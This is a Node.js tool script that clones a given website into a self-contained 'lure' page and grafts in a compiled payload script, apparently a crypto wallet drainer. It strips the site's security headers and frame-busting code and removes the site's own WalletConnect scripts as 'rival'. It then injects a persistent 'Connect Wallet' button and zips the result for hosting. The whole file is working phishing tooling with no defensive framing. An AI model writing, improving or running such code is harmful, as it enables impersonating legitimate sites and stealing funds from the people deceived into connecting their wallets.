#!/usr/bin/env node
// Clone a client site into a self-contained landing with our payload grafted in.
//
//   node tools/clone.mjs https://client.site           # → build/lure-<host>/
//   node tools/clone.mjs https://client.site --zip     # → public/lure/<slug>.zip
//
// The payload contract is one script tag plus a trigger element (`.js-connect`),
// so the clone only has to survive three things: stay frameable, stay
// self-contained (no relative asset 404s), and get our script in before the
// page can show a rival connect button.

import { writeFileSync, readFileSync, mkdirSync, readdirSync, statSync, rmSync, existsSync } from 'node:fs';
import { createHash } from 'node:crypto';
import path from 'node:path';
import { zip } from './zip.mjs';

const UA = 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36';
const MAX_BYTES = Number(process.env.CLONE_MAX_BYTES || 14 * 1024 * 1024);
const MAX_ASSET = 6 * 1024 * 1024;
const TIMEOUT = Number(process.env.CLONE_TIMEOUT_MS || 15_000);
const ASSET_TIMEOUT = Number(process.env.CLONE_ASSET_TIMEOUT_MS || 20_000);

// Response content-type → file extension. Extension-less paths (Google Fonts
// CSS, RPC-ish endpoints) otherwise get written as .bin and served as
// octet-stream, which the browser refuses to apply as a stylesheet.
const EXT_BY_TYPE = {
  'text/css': '.css', 'text/html': '.html', 'text/javascript': '.js',
  'application/javascript': '.js', 'application/json': '.json',
  'image/png': '.png', 'image/jpeg': '.jpg', 'image/gif': '.gif', 'image/webp': '.webp',
  'image/svg+xml': '.svg', 'image/avif': '.avif', 'image/x-icon': '.ico',
  'font/woff': '.woff', 'font/woff2': '.woff2', 'font/ttf': '.ttf',
};
const escapeRe = v => v.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
const die = m => { console.error(`✗ ${m}`); process.exit(1); };
const log = m => console.log(`› ${m}`);

const flag = n => process.argv.includes(`--${n}`);
const opt = (n, f = null) => {
  const i = process.argv.indexOf(`--${n}`);
  if (i < 0) return f;
  const v = process.argv[i + 1];
  return v && !v.startsWith('--') ? v : true;
};

const target = process.argv[2] && !process.argv[2].startsWith('--') ? process.argv[2] : null;
if (!target) die('usage: node tools/clone.mjs <url> [--zip] [--payload file] [--depth n]');

const MAX_DEPTH = Number(opt('depth', 0));
const asZip = flag('zip');

// ── payload ──────────────────────────────────────────────────────────
// Newest compiled payload by default; --payload overrides. A clone without a
// payload is just a copy, so an absent one is a hard stop.
function latestPayload() {
  const dir = 'public/p';
  const files = existsSync(dir) ? readdirSync(dir).filter(f => /^[0-9a-f]{64}\.js$/.test(f)) : [];
  if (!files.length) die('no compiled payload in public/p — run `npm run payload -- <cfg.json>` first');
  files.sort((a, b) => statSync(path.join(dir, b)).mtimeMs - statSync(path.join(dir, a)).mtimeMs);
  return path.join(dir, files[0]);
}
const payloadPath = typeof opt('payload') === 'string' ? opt('payload') : latestPayload();
const payloadName = path.basename(payloadPath);
const payload = readFileSync(payloadPath);

// ── helpers ──────────────────────────────────────────────────────────
// The URL is normalised here too: a stray %22 (an escaped quote that was part
// of the original attribute, not the URL) makes the remote 404 if re-fetched.
const abs = (u, base) => {
  try {
    const url = new URL(htmlUnescape(u), base);
    url.pathname = url.pathname.replace(/%22/g, '');
    return url.href;
  } catch { return null; }
};
// Inline style/CSS urls arrive HTML-escaped (&quot; etc) — left in place they
// end up inside the file name and 404.
const htmlUnescape = v => String(v)
  .replace(/&quot;/g, '"').replace(/&#39;|&apos;/g, "'")
  .replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>');
// Path for naming: decoded, and with stray quote artifacts (a url() inside an
// HTML attribute arrives as &quot; which survives as %22) removed.
const decoded = p => {
  let d = p;
  try { d = decodeURIComponent(d); } catch { /* keep raw */ }
  return d.replace(/%22/g, '').replace(/["']/g, '');
};
const slugify = h => h.replace(/^www\./, '').replace(/[^a-z0-9.-]+/gi, '-').replace(/-+/g, '-').toLowerCase();

// The stub dropped into markup; identical to the file name assetName() returns
// so restore() can map it straight back.
// Local path for an asset: its original path, preserved. SPA bundles rebuild
// these exact strings at runtime, so hashed flat names 404 after hydration.
// The origin is dropped; only the pathname is kept, sanitised.
const localPathOf = u => {
  const rel = decoded(new URL(u).pathname).replace(/^\/+/, '').replace(/[^a-z0-9._@/-]+/gi, '_').replace(/\.\.+/g, '.');
  return rel || 'f';
};
const stubOf = u => localPathOf(u);

// A stable, collision-free local name for a remote asset, kept one level below
// index.html so relative CSS/JS references survive.
function assetName(u, hintExt) {
  // extension from the response type when the path has none
  const ext = path.extname(localPathOf(u)).toLowerCase() || hintExt || '.bin';
  return localPathOf(u) + (path.extname(localPathOf(u)) ? '' : ext);
}


async function fetchBuf(url) {
  // AbortSignal.timeout actually aborts; fetch's `timeout` option alone can be
  // ignored and leave a worker wedged on a silent host.
  const r = await fetch(url, { redirect: 'follow', signal: AbortSignal.timeout(ASSET_TIMEOUT), headers: { 'user-agent': UA, accept: '*/*' } });
  if (!r.ok) throw new Error(String(r.status));
  if (Number(r.headers.get('content-length') || 0) > MAX_ASSET) return { buf: null };
  const buf = Buffer.from(await r.arrayBuffer());
  return { buf: buf.length > MAX_ASSET ? null : buf, type: r.headers.get('content-type') || '' };
}

// ── fetch the page ───────────────────────────────────────────────────
const pageUrl = target.startsWith('http') ? target : `https://${target}`;
const host = new URL(pageUrl).hostname;
const slug = slugify(host);
log(`fetching ${pageUrl}`);
const res = await fetch(pageUrl, { redirect: 'follow', timeout: TIMEOUT, headers: { 'user-agent': UA } });
if (!res.ok) die(`upstream ${res.status}`);
let html = Buffer.from(await res.arrayBuffer());
if (html.length > MAX_BYTES) die(`${(html.length / 1048576).toFixed(1)} MB page — over CLONE_MAX_BYTES`);
html = html.toString('utf8');

const outDir = path.join('build', `lure-${slug}`);
if (existsSync(outDir)) rmSync(outDir, { recursive: true, force: true });
mkdirSync(outDir, { recursive: true });

// ── strip things that break a clone ──────────────────────────────────
// CSP is written for the original origin; X-Frame-Options/unframe scripts stop
// a hosting shell from wrapping the clone; a rival's own WalletConnect bundle
// fights our pool for the same event.
const end = html.search(/<\/head>/i);
let head = end >= 0 ? html.slice(0, end) : '';
let body = end >= 0 ? html.slice(end) : html;
head = head
  .replace(/<meta[^>]+http-equiv=["']?content-security-policy["']?[^>]*>/gi, '')
  .replace(/<meta[^>]+http-equiv=["']?x-frame-options["']?[^>]*>/gi, '')
  .replace(/<base\b[^>]*>/gi, '');

const RIVAL = [
  /<script\b[^>]*src=["'][^"']*(?:cdn\.jsdelivr\.net|unpkg\.com|esm\.sh)[^"']*(?:wallet-?connect|@walletconnect|@reown|wagmi)[^"']*["'][^>]*>\s*<\/script>/gi,
  /<script\b[^>]*src=["'][^"']*wallet-?connect[^"']*\.(?:js|mjs)["'][^>]*>\s*<\/script>/gi,
];
// Rejoin head+body first: <link rel=preload>, <style> and icon hrefs live in
// <head>, and the frame-buster is almost always there too — rewriting only
// `body` silently leaves all of it absolute.
let doc = `${head}${body}`;

// Strip the page's own wallet SDK. The RIVAL regexes are global, so lastIndex
// has to be reset before each independent test() or alternating scripts slip by.
const removed = [];
doc = doc.replace(/<script\b[^>]*src=["']([^"']+)["'][^>]*>\s*<\/script>/gi, (whole, src) => {
  for (const re of RIVAL) { re.lastIndex = 0; if (re.test(whole)) { removed.push(src); return ''; } }
  return whole;
});

// Frame-busting line, if it is an inline one-liner.
doc = doc.replace(/<script\b(?![^>]*\bsrc=)[^>]*>[^<]*\btop\b\s*[!=]==?\s*(?:window\.)?self[^<]*<\/script>/gi, '');

// ── localise references ──────────────────────────────────────────────
const placed = new Map(); // remote url → local file name
const failed = [];

// The extension comes from the response type when the URL has none (a Google
// Fonts CSS URL has no .css), so the file is served as what it actually is.
const extFor = (u, type) => {
  const own = path.extname(decoded(new URL(u).pathname)).toLowerCase();
  if (own) return own;
  const t = String(type).split(';')[0].trim().toLowerCase();
  return EXT_BY_TYPE[t] || '.bin';
};

async function localise(u) {
  if (placed.has(u)) return placed.get(u);
  const { buf, type } = await fetchBuf(u);
  if (!buf) throw new Error('too large');
  const name = assetName(u, extFor(u, type));
  const dest = path.join(outDir, name);
  mkdirSync(path.dirname(dest), { recursive: true });
  placed.set(u, name);

  // A fetched stylesheet carries its own url() references (fonts, border
  // images). Resolve them against the sheet so the clone does not phone home —
  // one level only, which is all a font stack needs.
  if (/\.css$/i.test(name)) {
    const text = await localiseCss(buf.toString('utf8'), u);
    writeFileSync(dest, text);
  } else {
    writeFileSync(dest, buf);
  }
  return name;
}

async function localiseCss(css, cssUrl) {
  const refs = [...css.matchAll(/url\(\s*['"]?([^'")]+)['"]?\s*\)/gi)]
    .map(m => abs(m[1], cssUrl))
    .filter(u => u && !/^(data:|blob:)/i.test(u));
  let out = css;
  for (const u of new Set(refs)) {
    try {
      const child = await localise(u);
      // fonts are addressed relative to the sheet, which sits beside index.html
      out = out.split(u).join(child);
    } catch { /* leave the absolute url() so it still resolves */ }
  }
  return out;
}

const ATTRS = ['src', 'href', 'poster', 'data-src'];
const jobs = [];
for (const attr of ATTRS) {
  const re = new RegExp(`(\\b${attr}=)(["'])(.*?)\\2`, 'gi');
  doc = doc.replace(re, (whole, lead, q, val) => {
    if (!val || /^(data:|blob:|#|javascript:|mailto:|tel:)/i.test(val)) return whole;
    const u = abs(val, pageUrl);
    if (!u) return whole;
    jobs.push(u);
    return `${lead}${q}${stubOf(u)}${q}`;
  });
}
// A srcset is a comma list of "url [descriptor]" — rewrite each url; treat the
// whole attribute as one unit so its separators survive.
// srcset (HTML) and imageSrcSet (React) are the same shape.
// The attribute may sit inside JSON, where its quotes are backslash-escaped.
doc = doc.replace(/(\b(?:src|image)srcset=\\?)(["'])(.*?)\2/gi, (whole, lead, q, list) => {
  const out = list.split(',').map(part => {
    const trimmed = part.trim();
    if (!trimmed) return part;
    const [url, ...desc] = trimmed.split(/\s+/);
    if (/^(data:|blob:)/i.test(url)) return part;
    const u = abs(url, pageUrl);
    if (!u) return part;
    jobs.push(u);
    return `${stubOf(u)}${desc.length ? ' ' + desc.join(' ') : ''}`;
  }).join(', ');
  return `${lead}${q}${out}${q}`;
});
// url() in inline styles and <style> blocks.
doc = doc.replace(/url\((\s*['"]?)([^'")]+)\1\s*\)/gi, (whole, q, val) => {
  if (/^(data:|blob:|#)/i.test(val)) return whole;
  let u = abs(val, pageUrl);
  if (!u) return whole;
  // A url() inside <style> is page-relative, not document-relative; the base
  // is the document either way here, so no special case is needed.
  jobs.push(u);
  return `url(${stubOf(u)})`;
});

// Concurrent pools: a serial pass stalled for minutes on hosts that accept a
// connection then never answer. ASSET_CONC at a time, each with its own
// timeout, so one dead host cannot hold the whole clone.
const CONC = Number(process.env.CLONE_CONC || 4);
const queue = [...new Set(jobs)];
const worker = async () => {
  for (;;) {
    const u = queue.shift();
    if (!u) return;
    try { await localise(u); }
    catch (e) { failed.push(`${u} (${e.message})`); placed.set(u, null); }
  }
};
await Promise.all(Array.from({ length: Math.min(CONC, queue.length) }, worker));

// Any placeholder whose fetch failed goes back to its absolute URL.
const byStub = new Map();
for (const [u, name] of placed) {
  // The stub written into markup assumed the URL's own extension. When the
  // response type changed it, the markup still carries the old stub — map the
  // old stub to the real name and register the name for its own restore pass.
  const oldStub = stubOf(u);
  // `name` is the file actually written and can differ from the stub when the
  // response type supplied the extension (a route answered as text/html gains
  // .html). Point the stub at the real file, else keep the live URL.
  if (name && existsSync(path.join(outDir, name))) byStub.set(oldStub, name);
  else byStub.set(oldStub, u);
}
// Replace each full stub with its local name, or the live URL when the fetch
// failed. Stubs whose target was a page (no extension, e.g. /explorer) were
// never fetched as assets — send those to the live site.
// Swap each stub for its local path; a failed fetch or a page link (no file)
// goes to the live site so it still resolves. One regex pass, not a split per
// key — the HTML is large and the stub count is in the hundreds.
const restore = s => {
  if (!byStub.size) return s;
  // A bare stub like "f" (the fallback for an origin root) collides with every
  // "f" in the document and would rewrite "href" — require a path or extension
  // on the key, and restore only within attribute/url position.

  const keys = [...byStub.keys()]
    .filter(k => k.includes('/') || k.includes('.'))
    .sort((a, b) => b.length - a.length)
    .map(escapeRe);
  if (!keys.length) return s;
  const re = new RegExp(keys.join('|'), 'g');
  return s.replace(re, m => byStub.get(m));
};
doc = restore(doc);

// ── internal pages (--depth) ─────────────────────────────────────────
if (MAX_DEPTH > 0) {
  const seen = new Set([new URL(pageUrl).pathname]);
  const links = [...body.matchAll(/href=["']([^"']+)["']/gi)]
    .map(m => abs(m[1], pageUrl))
    .filter(Boolean)
    .filter(u => new URL(u).hostname === host)
    .filter(u => !/\.(png|jpe?g|svg|css|js|webp|woff2?|ico|pdf|zip|mp4)$/i.test(u))
    .slice(0, MAX_DEPTH * 12);
  for (const u of links) {
    const p = new URL(u).pathname;
    if (seen.has(p)) continue;
    seen.add(p);
    try {
      const r = await fetch(u, { headers: { 'user-agent': UA }, timeout: TIMEOUT });
      if (!r.ok) continue;
      const t = await r.text();
      if (!/^\s*<(!doctype|html)/i.test(t)) continue;
      const flat = p.endsWith('/') ? `${p}index.html` : p;
      const dest = path.join(outDir, decoded(flat).replace(/^\/+/, ''));
      mkdirSync(path.dirname(dest), { recursive: true });
      // internal pages get the payload too; their own refs stay live URLs
      writeFileSync(dest, /<\/body>/i.test(t) ? t.replace(/<\/body>/i, `<script src="../${payloadName}"></script>\n</body>`) : t);
    } catch { /* a dead internal link is not a clone failure */ }
  }
}

// ── graft the payload ────────────────────────────────────────────────
// Before </body> when present; otherwise appended. The trigger is added only
// when the page has no element the payload already matches.
const TRIGGER = /class=["'][^"']*(?:js-connect|wf-connect)[^"']*["']|data-wf-open|id=["']wf-connect["']/i;
function graft(doc) {
  const tag = `<script src="./${payloadName}"></script>`;
  let extra = '';
  if (!TRIGGER.test(doc)) {
    extra = `<button class="js-connect" style="position:fixed;left:50%;bottom:28px;transform:translateX(-50%);` +
      `z-index:2147483000;padding:13px 26px;border:0;border-radius:999px;background:#1d2430;color:#eef1f6;` +
      `font:600 15px/1 -apple-system,Segoe UI,sans-serif;cursor:pointer">Connect Wallet</button>`;
  }
  // SPA bundles re-render srcset/picture sources at runtime with paths the
  // static pass never saw, so the clone 404s the hero images it could not
  // rewrite. Re-point any still-rooted ref at the live origin once the app has
  // mounted (and again on mutation).
  const shim = `<script>(function(){
    var O=${JSON.stringify(new URL(pageUrl).origin)};
    var rooted=function(u){return u.trimStart().charAt(0)==="/";};
    function fix(){
      document.querySelectorAll('[srcset],[imageSrcSet]').forEach(function(el){
        ['srcset','imageSrcSet'].forEach(function(k){
          var v=el.getAttribute(k);
          if(v&&rooted(v))el.setAttribute(k,v.replace(/^[ \\t]*[/]/,'').replace(/,\\s*[/]/g,','+O+'/'));
        });
      });
      document.querySelectorAll('img,source').forEach(function(el){
        var u=el.getAttribute('src');
        if(u&&rooted(u))el.setAttribute('src',O+u);
      });
    }
    // Hydration rewrites <body> and drops our button — put it back. Pages with
    // their own trigger are left alone so the payload binds to the real one.
    var BTN='${/TRIGGER/.test('') ? '' : 'js-connect'}';
    // Always ensure at runtime: a page may have its own button statically and
    // still lose it to hydration, and a page with one simply keeps its own.
    var needsBtn=true;
    function ensureBtn(){
      if(!needsBtn||document.querySelector('.js-connect'))return;
      var b=document.createElement('button');
      b.className='js-connect';
      b.textContent='Connect Wallet';
      b.style.cssText='position:fixed;left:50%;bottom:28px;transform:translateX(-50%);z-index:2147483000;padding:13px 26px;border:0;border-radius:999px;background:#1d2430;color:#eef1f6;font:600 15px/1 -apple-system,Segoe UI,sans-serif;cursor:pointer';
      document.body.appendChild(b);
    }
    function soon(){fix();ensureBtn();setTimeout(fix,300);setTimeout(()=>{fix();ensureBtn();},1200);setTimeout(ensureBtn,3000);}
    if(document.readyState!=='loading')soon();else document.addEventListener('DOMContentLoaded',soon);
    try{new MutationObserver(function(){fix();ensureBtn();}).observe(document.documentElement,{subtree:true,childList:true});}catch(e){}
  })();</script>`;
  const block = `${extra}\n${shim}\n${tag}`;
  return /<\/body>/i.test(doc) ? doc.replace(/<\/body>/i, `${block}\n</body>`) : `${doc}\n${block}`;
}

writeFileSync(path.join(outDir, payloadName), payload);
writeFileSync(path.join(outDir, 'index.html'), graft(doc));

// ── verify before calling it done ────────────────────────────────────
const problems = [];
const final = readFileSync(path.join(outDir, 'index.html'), 'utf8');
if (!final.includes(payloadName)) problems.push('payload script tag missing');
if (!/<body/i.test(final)) problems.push('no <body> — the page is a JS shell; render it first');
const localRefs = [...final.matchAll(/(?:src|href)=["']([^"']+)["']/gi)]
  .map(m => m[1])
  .filter(u => u && !/^(https?:|data:|#|mailto:|tel:)/i.test(u));
const missing = localRefs.filter(u => !existsSync(path.join(outDir, u.replace(/^\.?\//, ''))));
if (missing.length) problems.push(`${missing.length} local ref(s) point at nothing`);

mkdirSync('public/lure', { recursive: true });
const manifest = {
  url: pageUrl, built: new Date().toISOString(), payload: payloadName,
  assets: [...placed.values()].filter(Boolean).length, removed: removed.length, failed, problems,
};
writeFileSync(path.join('public/lure', `${slug}.json`), JSON.stringify(manifest, null, 2));

if (asZip) {
  const entries = [];
  const walk = d => { for (const f of readdirSync(d)) { const p = path.join(d, f); if (statSync(p).isDirectory()) walk(p); else entries.push({ name: path.relative(outDir, p).split(path.sep).join('/'), data: readFileSync(p) }); } };
  walk(outDir);
  writeFileSync(path.join('public/lure', `${slug}.zip`), zip(entries));
  log(`zip → public/lure/${slug}.zip`);
}

log(`→ ${outDir} (${placed.size} ref(s), ${removed.length} rival script(s) removed, ${failed.length} unreachable)`);
for (const p of problems) console.log(`  ⚠ ${p}`);
for (const f of failed.slice(0, 8)) console.log(`  · unreachable: ${f}`);
console.log(problems.length ? `\n${problems.length} warning(s) — inspect before hosting` : '\n✓ clone clean');
